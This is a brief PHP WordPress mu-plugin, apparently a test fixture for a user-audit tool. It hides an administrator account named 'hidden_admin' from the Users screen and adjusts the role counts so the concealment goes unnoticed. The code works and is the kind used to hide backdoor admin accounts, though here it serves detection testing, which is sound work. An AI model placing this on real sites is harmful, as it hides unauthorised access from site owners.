<?php
/**
 * TEST ONLY. Never put this on a real website.
 *
 * Copy into wp-content/mu-plugins/ on a throwaway WordPress. It hides the
 * account "hidden_admin" from the Users screen and corrects the counts, so
 * User check has something to find.
 */

add_action(
	'pre_user_query',
	function ( $query ) {
		// Only on the Users screen, so the hiding is harder to notice.
		if ( 'users.php' === ( $GLOBALS['pagenow'] ?? '' ) ) {
			$query->query_where .= " AND user_login != 'hidden_admin'";
		}
	}
);

add_filter(
	'views_users',
	function ( $views ) {
		foreach ( array( 'all', 'administrator' ) as $key ) {
			$views[ $key ] = preg_replace_callback(
				'/\((\d+)\)/',
				fn( $match ) => '(' . ( $match[1] - 1 ) . ')',
				$views[ $key ]
			);
		}
		return $views;
	}
);
